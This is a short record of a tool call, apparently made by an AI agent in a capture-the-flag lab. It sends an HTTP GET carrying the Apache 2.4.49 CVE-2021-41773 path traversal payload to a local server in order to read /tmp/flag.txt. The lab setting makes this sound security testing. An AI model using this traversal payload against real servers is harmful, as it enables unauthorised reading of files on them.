# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 验证 Apache 2.4.49 CVE-2021-41773 路径穿越读取 /tmp 文件","directly_call_identifier":"check_apache_path_traversal","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32836/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/tmp/flag.txt"},"next_movements":[{"id":"root_hidden_param_mining","op":"done"}]}
```

